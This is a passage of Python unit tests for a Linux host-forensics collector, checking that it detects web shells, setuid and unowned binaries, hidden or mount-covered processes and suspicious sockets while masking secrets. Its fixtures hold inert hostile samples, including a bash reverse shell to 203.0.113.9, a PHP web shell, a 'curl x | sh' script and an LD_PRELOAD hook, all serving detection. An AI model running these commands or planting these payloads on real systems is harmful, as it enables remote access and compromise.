        self.assertIn("a damaged database", summary["problems"][0])

    def test_every_package_listing_a_module_is_sent(self):
        self.fixture()
        unix = "/usr/lib/security/pam_unix.so"
        self.write("var/lib/dpkg/info/libpam-modules:amd64.list", f"{unix}\n".encode())
        self.write("var/lib/dpkg/info/other.list", f"{unix}\n".encode())
        self.present(unix)
        records = self.run_with(caps={})
        owner = records_named(records, "pam_module_owner")[0]
        self.assertTrue(owner["several"])
        self.assertEqual(
            owner["claims"],
            [{"package": "libpam-modules", "arch": "amd64"}, {"package": "other"}],
        )

    def test_unowned_shared_library_without_execute_bit(self):
        self.fixture()
        self.write("usr/lib/x86_64-linux-gnu/libprocesshider.so", b"\x7fELF hide").chmod(0o644)
        self.write("usr/lib/x86_64-linux-gnu/notes.txt", b"x").chmod(0o644)
        records = self.run_with(caps={})
        unowned = {r["path"] for r in records_named(records, "unowned_executable")}
        self.assertIn("/usr/lib/x86_64-linux-gnu/libprocesshider.so", unowned)
        self.assertNotIn("/usr/lib/x86_64-linux-gnu/notes.txt", unowned)

    def test_opt_moved_under_var_is_still_local(self):
        self.fixture()
        shutil.rmtree(Path(self.root, "opt"))
        self.write("var/opt/app/run", b"\x7fELF app").chmod(0o755)
        os.symlink("var/opt", Path(self.root, "opt"))
        records = self.run_with(caps={})
        unowned = {r["path"]: r for r in records_named(records, "unowned_executable")}
        self.assertTrue(unowned["/var/opt/app/run"]["local"])

    def test_limits_are_reported_and_dropped_findings_counted(self):
        self.fixture()
        records = self.run_with(caps={}, MAX_FILE_FINDINGS=1)
        summary = records_named(records, "system_files_summary")[0]
        self.assertEqual(summary["dropped"]["unowned_executable"], 3)
        self.assertEqual(summary["counts"]["unowned"], 5)  # counted past the limit (rootshell too)
        records = self.run_with(caps={}, MAX_SYSTEM_ENTRIES=3)
        summary = records_named(records, "system_files_summary")[0]
        self.assertEqual(summary["truncated_reason"], "entries")

    def test_hard_linked_finding_is_not_hashed(self):
        self.fixture()
        self.write("var/lib/secret", b"CanaryLinked")
        os.link(Path(self.root, "var/lib/secret"), Path(self.root, "usr/local/bin/linked"))
        Path(self.root, "usr/local/bin/linked").chmod(0o755)
        records = self.run_with(caps={}, PACKAGE_OWNER_UID=os.getuid())
        found = {r["path"]: r for r in records_named(records, "unowned_executable")}
        self.assertNotIn("sha256", found["/usr/local/bin/linked"])
        self.assertIn("hard-linked", found["/usr/local/bin/linked"]["hash_skipped"])

    def test_real_capability_attribute(self):
        target = self.write("usr/bin/capped", b"x")
        try:
            os.setxattr(target, "security.capability", vfs_cap(1 << 7))
        except OSError:
            self.skipTest("setting security.capability needs root (CAP_SETFCAP)")
        records = self.run_with()
        found = {r["path"]: r for r in records_named(records, "privileged_file")}
        self.assertEqual(found["/usr/bin/capped"]["capabilities"], "cap_setuid=ep")


def unusual_settings(web_roots=None):
    value = json.loads(settings(["unusual_files"]))
    if web_roots is not None:
        value["web_roots"] = web_roots
    return json.dumps(value)


class UnusualFilesTests(FixtureRoot):
    def run_unusual(self, web_roots=None):
        collector = load_collector(self.root)
        collector.file_capabilities = lambda absolute: ({}, None)
        out = io.BytesIO()
        collector.main(unusual_settings(web_roots), out=out)
        return [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]

    def scratch_fixture(self):
        self.write("tmp/.x/payload", b"\x7fELF miner").chmod(0o755)
        self.write("tmp/kworker", b"#!/bin/sh\ncurl x | sh\n").chmod(0o755)
        self.write("tmp/[kthreadd]", b"\x7fELF").chmod(0o644)
        Path(self.root, "tmp/...").mkdir()
        self.write("tmp/notes.txt", b"just text")
        old = self.write("tmp/backdated", b"\x7fELF", age_days=400)
        old.chmod(0o755)  # changes ctime to now; mtime stays 400 days old
        self.write("tmp/rootsh", b"\x7fELF sh").chmod(0o4755)
        self.write("var/tmp/stash.tar", b"tar")
        self.write("dev/shm/.s", b"\x7fELF").chmod(0o755)
        self.write("dev/.udev-rootkit/lib.so", b"\x7fELF")
        self.write("dev/sdz", b"not a device")  # a regular file in /dev

    def test_scratch_places_and_dev(self):
        self.scratch_fixture()
        records = self.run_unusual(web_roots=[])
        files = {r["path"]: r for r in records_named(records, "unusual_file")}
        self.assertIn("/tmp/notes.txt", files)  # everything listed in scratch places
        self.assertNotIn("sha256", files["/tmp/notes.txt"])  # not runnable: not hashed
        self.assertEqual(files["/tmp/.x/payload"]["kind"], "elf")
        self.assertIn("hidden", files["/tmp/.x/payload"]["name_flags"])
        self.assertEqual(
            files["/tmp/.x/payload"]["sha256"], hashlib.sha256(b"\x7fELF miner").hexdigest()
        )
        self.assertEqual(files["/tmp/kworker"]["kind"], "script")
        self.assertIn("system_name", files["/tmp/kworker"]["name_flags"])
        self.assertIn("kernel_thread_name", files["/tmp/[kthreadd]"]["name_flags"])
        self.assertIn("dots_or_spaces_only", files["/tmp/..."]["name_flags"])
        self.assertGreater(files["/tmp/backdated"]["changed_after_modified_seconds"], 300 * DAY)
        self.assertTrue(files["/tmp/rootsh"]["setuid"])
        self.assertIn("/var/tmp/stash.tar", files)
        self.assertIn("/dev/shm/.s", files)
        self.assertIn("/dev/sdz", files)
        self.assertIn("/dev/.udev-rootkit", files)
        self.assertEqual(sources(records), {})  # no contents
        self.assertEqual(records[-1]["modules"]["unusual_files"]["status"], "ok")

    def test_web_roots_default_and_host_override(self):
        self.write("var/www/app/index.php", b"<?php echo 1;")
        self.write("var/www/app/uploads/photo.jpg", b"jpeg")
        self.write("var/www/app/uploads/shell.php", b"<?php system($_GET[c]);")
        self.write("var/www/app/.htaccess", b"Options -Indexes")
        self.write("srv/app/public/x.phtml", b"<?php")
        records = self.run_unusual()
        web = {r["path"] for r in records_named(records, "web_file")}
        self.assertEqual(
            web,
            {"/var/www/app/index.php", "/var/www/app/uploads/shell.php", "/var/www/app/.htaccess"},
        )
        self.assertEqual(records_named(records, "web_roots")[0]["source"], "default")
        summary = [w for w in records_named(records, "walk_summary") if w["place"] == "/var/www"][0]
        self.assertEqual(summary["not_listed"], 3)  # app, uploads, photo.jpg: counted only
        records = self.run_unusual(web_roots=["/srv/app"])
        web = {r["path"] for r in records_named(records, "web_file")}
        self.assertEqual(web, {"/srv/app/public/x.phtml"})  # the host's list replaces the defaults
        self.assertEqual(
            records_named(records, "web_roots")[0],
            {"roots": ["/srv/app"], "source": "host", "walks": "tagged"},
        )

    def test_privileged_files_outside_system_directories(self):
        self.write("home/jch/.cache/x", b"\x7fELF").chmod(0o4755)
        self.write("usr/bin/dockerd", b"\x7fELF").chmod(0o755)  # a runtime is installed
        self.write("var/lib/docker/overlay2/abc/diff/usr/bin/su", b"\x7fELF").chmod(0o4755)
        self.write("var/tmp/rootsh", b"\x7fELF").chmod(0o4755)
        self.write("srv/data/report.csv", b"a,b")
        records = self.run_unusual(web_roots=[])
        privileged = [r["path"] for r in records_named(records, "privileged_file")]
        self.assertEqual(privileged, ["/home/jch/.cache/x"])  # not docker's, not twice
        listed = [r["path"] for r in records_named(records, "unusual_file")]
        self.assertIn("/var/tmp/rootsh", listed)
        pruned = [
            w for w in records_named(records, "walk_summary") if w["not_descended"].get("pruned")
        ]
        self.assertTrue(pruned)

    def test_protected_files_are_not_even_sniffed(self):
        self.write("etc/passwd", b"jch:x:1000:1000::/home/jch:/bin/bash\n")
        self.write("home/jch/.bash_history", b"#!not really a script\n")
        Path(self.root, "tmp").mkdir()
        os.link(Path(self.root, "home/jch/.bash_history"), Path(self.root, "tmp/h"))
        records = self.run_unusual(web_roots=[])
        entry = {r["path"]: r for r in records_named(records, "unusual_file")}["/tmp/h"]
        self.assertNotIn("kind", entry)  # its first bytes weren't read

    def test_container_storage_is_searched_without_a_runtime(self):
        self.write("var/lib/containers/.x/sh", b"\x7fELF").chmod(0o4755)
        records = self.run_unusual(web_roots=[])
        privileged = [r["path"] for r in records_named(records, "privileged_file")]
        self.assertEqual(privileged, ["/var/lib/containers/.x/sh"])

    def test_every_other_top_level_directory_and_files_in_root(self):
        self.write("data/.sh", b"\x7fELF").chmod(0o4755)
        self.write(".rootkit", b"\x7fELF").chmod(0o4755)
        self.write("usr/bin/passwd", b"\x7fELF").chmod(0o4755)  # system_files' place
        records = self.run_unusual(web_roots=[])
        privileged = sorted(r["path"] for r in records_named(records, "privileged_file"))
        self.assertEqual(privileged, ["/.rootkit", "/data/.sh"])

    def test_places_listed_in_part_are_still_searched(self):
        for i in range(5):
            self.write(f"var/tmp/junk{i}", b"")
        self.write("var/tmp/zz/rootsh", b"\x7fELF").chmod(0o4755)
        collector = load_collector(self.root)
        collector.file_capabilities = lambda absolute: ({}, None)
        collector.MAX_SCRATCH_ENTRIES = 3
        out = io.BytesIO()
        collector.main(unusual_settings([]), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        privileged = [r["path"] for r in records_named(records, "privileged_file")]
        self.assertIn("/var/tmp/zz/rootsh", privileged)

    def test_out_of_range_times_never_stop_the_walk(self):
        target = self.write("tmp/far", b"x")
        try:
            os.utime(target, (300000000000, 300000000000))
            if os.stat(target).st_mtime < 1e11:
                raise OSError("clamped")
        except (OSError, OverflowError):
            self.skipTest("this file system can't store such a time")
        self.write("tmp/later", b"x")
        records = self.run_unusual(web_roots=[])
        files = {r["path"]: r for r in records_named(records, "unusual_file")}
        self.assertIn("/tmp/later", files)
        self.assertIsNone(files["/tmp/far"]["mtime"])
        self.assertEqual(files["/tmp/far"]["time_out_of_range"]["mtime"], 300000000000)
        self.assertEqual(records[-1]["modules"]["unusual_files"]["status"], "ok")

    def test_error_text_is_masked_too(self):
        collector = load_collector(self.root)
        entry = {
            "path": "/tmp/password=CanaryErrorName",
            "error": "[Errno 13] Permission denied: '/tmp/password=CanaryErrorName'",
        }
        collector.mask_names(entry)
        self.assertNotIn("CanaryErrorName", json.dumps(entry))

    def test_disguised_web_shells_links_and_hidden_files(self):
        self.write("var/www/site/uploads/shell.php.jpg", b"<?php")
        self.write("var/www/site/x.shtml", b"<!--#exec cmd=id-->")
        self.write("var/www/site/.env", b"DB_PASSWORD=short")
        self.write("var/www/site/big.php", b"<?php" + b" " * (9 << 20))
        os.symlink("/", Path(self.root, "var/www/site/root.txt"))
        os.symlink("index.html", Path(self.root, "var/www/site/home.html"))
        records = self.run_unusual()
        web = {r["path"]: r for r in records_named(records, "web_file")}
        for listed in (
            "/var/www/site/uploads/shell.php.jpg",
            "/var/www/site/x.shtml",
            "/var/www/site/.env",
            "/var/www/site/root.txt",
        ):
            self.assertIn(listed, web)
        # A link inside the root too: the controller follows it to tell
        # what is served.
        self.assertEqual(web["/var/www/site/home.html"]["link_target"], "index.html")
        self.assertNotIn("sha256", web["/var/www/site/.env"])  # hidden data: not hashed
        self.assertIn("sha256", web["/var/www/site/uploads/shell.php.jpg"])
        self.assertEqual(web["/var/www/site/big.php"]["hash_skipped"], "larger than 8388608 bytes")

    def test_hidden_things_in_dev(self):
        Path(self.root, "dev").mkdir()
        os.symlink("/tmp/x", Path(self.root, "dev/.lnk"))
        os.mkfifo(Path(self.root, "dev/.pipe"))
        os.mkfifo(Path(self.root, "dev/initctl"))  # an ordinary pipe: belongs
        records = self.run_unusual(web_roots=[])
        files = {r["path"] for r in records_named(records, "unusual_file")}
        self.assertIn("/dev/.lnk", files)
        self.assertIn("/dev/.pipe", files)
        self.assertNotIn("/dev/initctl", files)

    def run_shares(self, **shares):
        collector = load_collector(self.root)
        collector.file_capabilities = lambda absolute: ({}, None)
        for name, value in shares.items():
            setattr(collector, name, value)
        out = io.BytesIO()
        collector.main(unusual_settings(None), out=out)
        return [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]

    def building(self, name="dracut", uid=0, real=0, state="S (sleeping)", words=()):
        status = f"Name:\t{name}\nState:\t{state}\nUid:\t{real}\t{uid}\t{uid}\t{uid}\n"
        self.write("proc/7/status", status.encode())
        self.write("proc/7/cmdline", b"".join(word + b"\0" for word in words))

    def test_only_a_running_build_of_roots_is_waited_for(self):
        for facts, wanted in (
            ({}, True),
            ({"name": "mkinitramfs"}, True),
            ({"name": "mkinitcpio"}, True),
            ({"name": "dracut-install"}, False),
            ({"name": "x dracut"}, False),
            ({"uid": 1000, "real": 1000}, False),
            ({"real": 1000}, False),  # su, through a link of a user's named dracut
            ({"state": "Z (zombie)"}, False),
            # As on Arch, whose script starts with "#!/usr/bin/env bash".
            ({"name": "bash", "words": (b"bash", b"/usr/bin/mkinitcpio", b"-P")}, True),
            ({"name": "bash", "words": (b"bash", b"-e", b"/usr/bin/mkinitcpio")}, True),
            ({"name": "bash", "words": (b"bash", b"/root/x", b"mkinitcpio")}, False),
            ({"name": "bash", "words": (b"-bash",)}, False),
            ({"name": "bash"}, False),
        ):
            self.building(**facts)
            self.assertEqual(load_collector(self.root).building_image(set()), wanted, facts)
        self.write("proc/7/status", b"")
        self.assertFalse(load_collector(self.root).building_image(set()))

    def test_a_command_line_that_blocks_is_read_once_in_the_whole_wait(self):
        self.building(name="bash", words=(b"bash", b"/usr/bin/mkinitcpio"))
        self.write("proc/8/status", b"Name:\tdracut\nState:\tS\nUid:\t0\t0\t0\t0\n")
        collector = load_collector(self.root)
        asked = []
        collector.read_proc_bounded = lambda name, limit: (asked.append(name), (None, True))[1]
        collector.IMAGE_BUILD_WAIT, collector.IMAGE_BUILD_POLL = 0.2, 0.02
        run, read = direct_run(collector)
        with unittest.mock.patch.object(collector.os, "listdir", lambda folder: ["7", "8"]):
            collector.wait_for_image_build(run, "unusual_files")
        self.assertEqual(asked, ["/proc/7/cmdline"])

    def test_a_start_up_image_being_built_is_waited_for(self):
        self.building()
        built = self.write("var/tmp/dracut.x/init", b"#!/bin/sh")
        self.write("var/tmp/tool", b"\x7fELF")
        collector = load_collector(self.root)
        collector.file_capabilities = lambda absolute: ({}, None)
        slept = []

        def sleep(seconds):
            slept.append(seconds)
            if len(slept) == 3:
                shutil.rmtree(built.parent)
                shutil.rmtree(Path(self.root, "proc/7"))

        out = io.BytesIO()
        with unittest.mock.patch.object(collector.time, "sleep", sleep):
            collector.main(unusual_settings(None), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        self.assertEqual(len(slept), 3)
        [wait] = records_named(records, "image_build")
        self.assertTrue(wait["finished"])
        files = {r["path"] for r in records_named(records, "unusual_file")}
        self.assertIn("/var/tmp/tool", files)
        self.assertNotIn("/var/tmp/dracut.x/init", files)

    def test_a_build_that_never_ends_hides_nothing(self):
        self.building()
        self.write("var/tmp/dracut.x/init", b"#!/bin/sh")
        records = self.run_shares(IMAGE_BUILD_WAIT=0.2, IMAGE_BUILD_POLL=0.05)
        [wait] = records_named(records, "image_build")
        self.assertFalse(wait["finished"])
        self.assertLess(wait["waited_seconds"], 10)  # and not the share of the whole time
        files = {r["path"] for r in records_named(records, "unusual_file")}
        self.assertIn("/var/tmp/dracut.x/init", files)

    def test_the_wait_keeps_to_the_collections_time(self):
        self.building()
        collector = load_collector(self.root)
        run, read = direct_run(collector, seconds=1)
        run.deadline -= 0.5
        before = run.deadline
        collector.wait_for_image_build(run, "unusual_files")
        [wait] = records_named(read(), "image_build")
        self.assertLess(wait["waited_seconds"], 1)  # a quarter of a second, and one look more
        self.assertAlmostEqual(run.deadline - before, wait["waited_seconds"], delta=0.1)
        self.assertLessEqual(run.deadline, run.overall)

    def test_a_module_knows_when_the_whole_collection_ends(self):
        collector = load_collector(self.root)
        seen = []
        collector.wait_for_image_build = lambda run, module: seen.append(run)
        collector.main(unusual_settings(None), out=io.BytesIO())
        limits = json.loads(unusual_settings(None))["limits"]
        self.assertAlmostEqual(
            seen[0].overall - seen[0].deadline,
            limits["overall_seconds"] - limits["module_seconds"],
            delta=2,
        )

    def test_nothing_is_waited_for_without_a_build(self):
        self.write("tmp/a", b"x")
        self.assertEqual(records_named(self.run_unusual(web_roots=[]), "image_build"), [])

    def test_a_search_out_of_its_time_share_never_stops_the_next(self):
        self.write("tmp/a", b"x")
        self.write("var/www/site/shell.php", b"<?php")
        self.write("home/jch/.x", b"\x7fELF").chmod(0o4755)
        # The scratch search gets no time: the web roots and the
        # privileged search still run.
        records = self.run_shares(SCRATCH_TIME_SHARE=0.0)
        self.assertEqual(records_named(records, "phase_time_limit")[0]["phase"], "scratch")
        self.assertIn(
            "/var/www/site/shell.php", [r["path"] for r in records_named(records, "web_file")]
        )
        self.assertIn(
            "/home/jch/.x", [r["path"] for r in records_named(records, "privileged_file")]
        )
        # The web roots get no time: the privileged search still runs.
        records = self.run_shares(WEB_TIME_SHARE=0.0)
        self.assertEqual(records_named(records, "phase_time_limit")[0]["phase"], "web_roots")
        self.assertIn(
            "/home/jch/.x", [r["path"] for r in records_named(records, "privileged_file")]
        )
        self.assertEqual(records[-1]["modules"]["unusual_files"]["status"], "ok")

    def test_collector_refuses_bad_web_roots(self):
        records = self.run_unusual(web_roots="/var/www")
        self.assertEqual(records[-1]["status"], "refused")

    def test_secret_shaped_names_are_masked(self):
        self.write("tmp/password=CanaryNameSecret.txt", b"x")
        os.symlink("https://u:CanaryLinkPass@h/x", Path(self.root, "tmp/link"))
        records = self.run_unusual(web_roots=[])
        raw = json.dumps(records)
        self.assertNotIn("CanaryNameSecret", raw)
        self.assertNotIn("CanaryLinkPass", raw)
        masked = [r for r in records_named(records, "unusual_file") if r.get("masked")]
        self.assertEqual(len(masked), 2)

    def test_name_flags(self):
        flags = load_collector("/nonexistent").name_flags
        self.assertEqual(flags("ok", "/a/ok"), [])
        self.assertIn("leading_or_trailing_space", flags("x ", "/x "))
        self.assertIn("control_characters", flags("a\nb", "/a\nb"))
        self.assertIn("non_ascii", flags("ѕshd", "/ѕshd"))  # Cyrillic s
        self.assertIn("hidden", flags("f", "/.cache/f"))


def fake_process(
    root,
    pid,
    ppid=1,
    comm="app",
    cmdline=b"app\0",
    environ=b"",
    exe="/usr/bin/app",
    fds=(),
    threads=(),
    uid=0,
    start=1000,
    maps=b"",
    netns=None,
):
    """A /proc/<pid> directory as the kernel lays it out (just what the
    collector reads)."""
    base = Path(root, "proc", str(pid))
    (base / "fd").mkdir(parents=True)
    (base / "task").mkdir()
    for tid in (pid,) + tuple(threads):
        (base / "task" / str(tid)).mkdir()
    fields = (
        ["S", str(ppid)]
        + ["0"] * 9
        + ["150", "50"]
        + ["0"] * 4
        + [str(1 + len(threads)), "0", str(start)]
    )
    (base / "stat").write_bytes(f"{pid} ({comm}) ".encode() + " ".join(fields).encode() + b"\n")
    (base / "status").write_bytes(
        f"Name:\t{comm}\nTgid:\t{pid}\nUid:\t{uid}\t{uid}\t{uid}\t{uid}\nGid:\t0\t0\t0\t0\n".encode()
    )
    (base / "cmdline").write_bytes(cmdline)
    (base / "environ").write_bytes(environ)
    (base / "cgroup").write_bytes(b"0::/system.slice/app.service\n")
    (base / "maps").write_bytes(maps)
    if netns:
        (base / "ns").mkdir()
        os.symlink(netns, base / "ns" / "net")
    if exe is not None:
        os.symlink(exe, base / "exe")
    os.symlink("/srv/app", base / "cwd")
    os.symlink("/", base / "root")
    for number, target in enumerate(fds):
        os.symlink(target, base / "fd" / str(number))
    return base


def proc_fixture(root):
    Path(root, "proc/sys/kernel").mkdir(parents=True)
    Path(root, "proc/sys/kernel/pid_max").write_bytes(b"64\n")
    Path(root, "proc/stat").write_bytes(b"cpu 1 2 3\nbtime 1790000000\n")
    Path(root, "proc/loadavg").write_bytes(b"0.1 0.2 0.3 1/6 40\n")
    Path(root, "proc/uptime").write_bytes(
        b"100000.00 1.00\n"
    )  # every fixture process started before
    Path(root, "proc/net").mkdir()
    Path(root, "proc/net/tcp").write_bytes(
        b"  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt"
        b"   uid  timeout inode\n"
        b"   0: 00000000:115C 00000000:0000 0A 00000000:00000000 00:00000000 00000000"
        b"     0        0 4242 1\n"
        b"   1: 0100007F:8F3A 097100CB:115C 01 00000000:00000000 00:00000000 00000000"
        b"  1000        0 4343 1\n"
    )
    Path(root, "proc/net/tcp6").write_bytes(
        b"  sl  local_address                         remote_address                        st\n"
        b"   0: 00000000000000000000000001000000:0016 00000000000000000000000000000000:0000 0A"
        b" 00000000:00000000 00:00000000 00000000     0        0 4444 1\n"
    )


class ProcessTests(FixtureRoot):
    def run_processes(self, hide=(), hide_first_time=(), module_seconds=60, **attributes):
        from unittest import mock

        collector = load_collector(self.root)
        collector.PID_MAX_LIMIT = 64  # the probe's floor, kept small for tests
        for name, value in attributes.items():
            setattr(collector, name, value)
        real_listdir = os.listdir
        proc = os.path.join(self.root, "proc")
        calls = []

        def listing(target):
            names = real_listdir(target)
            if os.path.normpath(str(target)) == proc:
                hidden = {str(p) for p in hide}
                if not calls:
                    hidden |= {str(p) for p in hide_first_time}
                calls.append(target)
                names = [n for n in names if n not in hidden]
            return names

        out = io.BytesIO()
        with mock.patch.object(collector.os, "listdir", side_effect=listing):
            collector.main(settings(["processes"], module_seconds=module_seconds), out=out)
        return [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]

    def fixture(self):
        proc_fixture(self.root)
        fake_process(self.root, 1, ppid=0, comm="systemd", cmdline=b"/sbin/init\0")
        fake_process(
            self.root,
            23,
            comm="kworker",
            cmdline=b"bash\0-c\0mysql -pCanaryProcPass db;"
            b" bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\0",
            environ=b"HOME=/root\0AWS_SECRET_ACCESS_KEY=CanaryEnvValue\0LD_PRELOAD=/tmp/.l.so\0",
            exe="/tmp/.x/kworker (deleted)",
            fds=(
                "socket:[4343]",
                "pipe:[9]",
                "/tmp/.x/log (deleted)",
                "/etc/hosts",
                "/memfd:p (deleted)",
            ),
            threads=(24,),
            uid=33,
        )
        fake_process(self.root, 31, comm="sshd", exe="/usr/sbin/sshd", fds=("socket:[4242]",))
        fake_process(self.root, 2, ppid=0, comm="kthreadd", cmdline=b"", exe=None)
        Path(self.root, "proc/23/loginuid").write_bytes(b"1000")
        Path(self.root, "proc/31/loginuid").write_bytes(b"4294967295")

    def test_processes_sockets_and_masking(self):
        self.fixture()
        records = self.run_processes()
        procs = {r["pid"]: r for r in records_named(records, "process")}
        bad = procs[23]
        self.assertTrue(bad["exe_deleted"])
        self.assertEqual(bad["uids"], [33, 33, 33, 33])
        self.assertEqual((bad["ppid"], bad["threads"], bad["cpu_seconds"]), (1, 2, 2.0))
        self.assertIn("/dev/tcp/203.0.113.9/4444", bad["cmdline"])  # the evidence stays
        self.assertNotIn("CanaryProcPass", json.dumps(records))  # the secret doesn't
        self.assertEqual(bad["loader_environment"], {"LD_PRELOAD": "/tmp/.l.so"})
        self.assertNotIn("CanaryEnvValue", json.dumps(records))
        self.assertEqual(bad["fds"], {"socket": 1, "pipe": 1, "file": 2, "memfd": 1})
        self.assertEqual(
            [f["target"] for f in bad["open_files"]],
            ["/tmp/.x/log (deleted)", "/memfd:p (deleted)"],
        )
        self.assertEqual(bad["std_streams"]["0"], {"kind": "socket", "inode": "4343"})
        self.assertEqual(bad["std_streams"]["1"], {"kind": "pipe"})
        self.assertTrue(procs[2]["kernel_thread"])
        self.assertEqual((bad["loginuid"], procs[31]["loginuid"]), (1000, 4294967295))
        self.assertNotIn("loginuid", procs[2])  # none to read
        sockets = {r["inode"]: r for r in records_named(records, "socket")}
        self.assertEqual(sockets["4242"]["local"], ["0.0.0.0", 4444])  # noqa: S104 - parsed, not bound
        self.assertEqual(sockets["4242"]["state"], "listen")
        self.assertEqual(sockets["4242"]["pids"], [31])
        self.assertEqual(sockets["4343"]["remote"], ["203.0.113.9", 4444])
        self.assertEqual(sockets["4343"]["pids"], [23])
        self.assertEqual(sockets["4444"]["local"], ["::1", 22])
        summary = records_named(records, "process_summary")[0]
        self.assertEqual(summary["kernel_tasks"], 6)
        self.assertTrue(summary["probe"]["complete"])
        self.assertEqual(records_named(records, "hidden_process"), [])  # thread 24 isn't one
        self.assertEqual(records[-1]["modules"]["processes"]["status"], "ok")

    def test_a_process_hidden_from_the_listing_is_found(self):
        self.fixture()
        fake_process(self.root, 40, comm="hidden", cmdline=b"/dev/shm/.h\0")
        records = self.run_processes(hide=(40,))
        hidden = records_named(records, "hidden_process")
        self.assertEqual([h["pid"] for h in hidden], [40])
        self.assertTrue(hidden[0]["hidden_from_listing"])
        self.assertEqual(records_named(records, "process_summary")[0]["probe"]["hidden"], 1)

    MOUNTS = (
        "22 1 8:1 / / rw - ext4 /dev/sda1 rw\n"
        "23 22 0:22 / /proc rw - proc proc rw\n"
        "24 23 0:23 / /proc/sys/fs/binfmt_misc rw - autofs systemd-1 rw,direct\n"
        "25 22 0:22 /23 /srv/jail/proc/23 rw - proc proc rw\n"  # not this /proc
    )

    def test_a_process_covered_by_a_mount_is_found(self):
        self.fixture()
        # What lies on top of 23 now: an init's folder, as if mounted there.
        table = self.MOUNTS + (
            "26 23 8:1 /tmp/an\\040empty /proc/23 rw - ext4 /dev/sda1 rw\n"
            "27 23 0:22 /1 /proc/23 rw shared:3 - proc proc rw\n"
            "28 27 0:9 / /proc/23/fd rw - tmpfs none rw\n"
        )
        self.write(OWN_MOUNTS, table.encode())
        records = self.run_processes()
        procs = {r["pid"]: r for r in records_named(records, "process")}
        # Nothing else read in the folder is sent: it isn't the process's own.
        cover = {"mounts": 3, "whole": True, "point": "/proc/23", "root": "/1", "fstype": "proc"}
        self.assertEqual(procs[23], {"pid": 23, "covered": cover})
        self.assertEqual([p for p in procs if "covered" in procs[p]], [23])
        self.assertEqual(records_named(records, "hidden_process"), [])
        summary = records_named(records, "process_summary")[0]
        self.assertTrue(summary["mounts_complete"])
        # The one gone: this test's own folder, which holds only the table of mounts.
        self.assertEqual((summary["counts"]["covered"], summary["counts"]["gone"]), (1, 1))
        sockets = {r["inode"]: r for r in records_named(records, "socket")}
        self.assertEqual(sockets["4343"]["pids"], [])  # held by a process that can't be told

    def test_an_empty_folder_over_a_process_is_not_one_that_ended(self):
        self.fixture()
        Path(self.root, "proc/40").mkdir()
        mount = "26 23 8:1 /tmp/e /proc/40 rw - ext4 /dev/sda1 rw\n"
        self.write(OWN_MOUNTS, (self.MOUNTS + mount).encode())
        records = self.run_processes()
        procs = {r["pid"]: r for r in records_named(records, "process")}
        self.assertEqual(procs[40]["covered"]["root"], "/tmp/e")
        self.assertEqual(records_named(records, "process_summary")[0]["counts"]["gone"], 1)

    def cover(self, *points, root="/x"):
        """The processes said to be covered, with `root` mounted at each of `points`."""
        lines = "".join(
            f"{n} 23 8:1 {root} {point} rw - ext4 /dev/sda1 rw\n"
            for n, point in enumerate(points, 40)
        )
        self.write(OWN_MOUNTS, (self.MOUNTS + lines).encode())
        records = self.run_processes(hide=(40,))
        self.assertEqual(records[-1]["modules"]["processes"]["status"], "ok")
        procs = records_named(records, "process")
        self.assertEqual(len(procs), len({r["pid"] for r in procs}))  # each once
        return {r["pid"]: r for r in procs if "covered" in r}, records

    def test_a_mount_over_one_file_of_a_process_is_said_and_nothing_there_is_read(self):
        self.fixture()
        # Each would end the module, or never answer.
        Path(self.root, "proc/23/status").write_bytes(b"Uid:\tx y z\n")
        Path(self.root, "proc/31/stat").unlink()
        os.mkfifo(Path(self.root, "proc/31/stat"))
        # 40 is also kept out of the listing: said here, not twice.
        fake_process(self.root, 40, comm="hidden", cmdline=b"/dev/shm/.h\0")
        covered, records = self.cover("/proc/23/status", "/proc/31/stat", "/proc/40/exe")
        self.assertEqual(sorted(covered), [23, 31, 40])
        self.assertEqual(covered[23]["covered"]["point"], "/proc/23/status")
        self.assertFalse(covered[23]["covered"]["whole"])
        self.assertEqual({len(r) for r in covered.values()}, {2})  # the PID and `covered`
        self.assertEqual(records_named(records, "hidden_process"), [])

    def test_characters_the_kernel_leaves_as_they_are_dont_move_a_mount_s_fields(self):
        self.fixture()
        for odd in "\r\v\f\x1c\x85\u2028":
            with self.subTest(odd=odd):
                self.assertEqual(sorted(self.cover("/proc/23", root=f"/a{odd}b")[0]), [23])
                self.assertEqual(self.cover("/srv", root=f"/x{odd}/proc/23")[0], {})
                self.assertEqual(sorted(self.cover(f"/proc/23/{odd}")[0]), [23])
                self.write(OWN_MOUNTS, f"40 22 0:9 /a{odd}b /srv/n rw - nfs h:/ rw\n".encode())
                self.assertEqual(load_collector(self.root).mount_table(), [("/srv/n", "nfs")])

    def test_a_mount_over_the_link_to_this_process_is_said(self):
        self.fixture()
        self.write("proc/self/mountinfo", b"22 1 8:1 / / rw - ext4 x rw\n")  # a false table
        for link in ("/proc/self", "/proc/thread-self"):
            covered, _ = self.cover(link)
            self.assertEqual(list(covered), [os.getpid()])
            self.assertEqual(covered[os.getpid()]["covered"]["point"], link)

    def test_a_covered_process_is_said_when_the_listing_has_no_time(self):
        self.fixture()
        self.write(OWN_MOUNTS, (self.MOUNTS + "26 23 8:1 /e /proc/23/fd rw - ext4 x rw\n").encode())
        records = self.run_processes(LISTING_TIME_SHARE=0.0)
        self.assertFalse(records_named(records, "process_summary")[0]["listing_complete"])
        self.assertEqual([r["pid"] for r in records_named(records, "process")], [23])

    def test_the_mount_that_matters_is_found_after_any_number_of_others(self):
        self.fixture()
        others = "".join(f"{n} 22 8:1 /{'d' * 200} /m/{n} rw - ext4 x rw\n" for n in range(30000))
        self.assertGreater(len(others), 4 * 1024 * 1024)  # where mount_table() stops
        mount = "26 23 8:1 /e /proc/23 rw - ext4 /dev/sda1 rw\n"
        self.write(OWN_MOUNTS, (self.MOUNTS + others + mount).encode())
        records = self.run_processes()
        covered = [r["pid"] for r in records_named(records, "process") if "covered" in r]
        self.assertEqual(covered, [23])

    def test_no_table_of_mounts_is_said(self):
        self.fixture()
        records = self.run_processes()
        summary = records_named(records, "process_summary")[0]
        self.assertFalse(summary["mounts_complete"])
        self.assertTrue(summary["listing_complete"])

    def test_an_empty_table_of_mounts_is_not_one_read_whole(self):
        self.fixture()
